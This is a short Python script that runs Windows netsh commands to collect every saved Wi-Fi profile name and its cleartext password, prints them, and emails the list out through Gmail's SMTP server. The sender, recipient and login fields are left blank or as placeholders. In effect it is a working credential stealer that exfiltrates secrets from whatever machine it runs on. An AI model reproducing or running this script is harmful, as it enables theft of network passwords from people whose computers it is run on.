import subprocess
import re
from email.message import EmailMessage
import smtplib

command = subprocess.run(["netsh", "wlan", "show", "profiles"], capture_output=True).stdout.decode()

profails_names = (re.findall(r"All User Profile\s*:\s*(.*)\r", command))


wifi_list = []

if profails_names:
    for name in profails_names:

        wifi_profail = {}

        profail_info = subprocess.run(["netsh", "wlan", "show", "profiles", name], capture_output=True).stdout.decode()

        if re.search(r"Security key\s:\s*Absent", profail_info):
            continue
        else:

            wifi_profail["ssid"] = name

            profail_info_pass = subprocess.run(["netsh", "wlan", "show", "profiles", name, "key=clear"], capture_output=True).stdout.decode()

            password = re.search("Key Content            : (.*)\r", profail_info_pass)

            if password == None:
                wifi_profail["password"] = None
            else:
                wifi_profail["password"] = password[1]

            wifi_list.append(wifi_profail)


    for x in range(len(wifi_list)):
        print("WiFi Name:", wifi_list[x]["ssid"])
        print("Password:", wifi_list[x]["password"])
        print("-"*40)


email_message = ""
for item in wifi_list:
    email_message += f"SSID : {item['ssid']}, password : {item['password']}\n"

email = EmailMessage()

email["from"] = ""

email["to"] = ""

email["subjects"] = "Wifi name and password"

email.set_content(email_message)


with smtplib.SMTP(host="smtp.gmail.com", port=587) as smtp:
    smtp.ehlo()
    smtp.starttls()
    smtp.login("email", "password")
    smtp.send_message(email)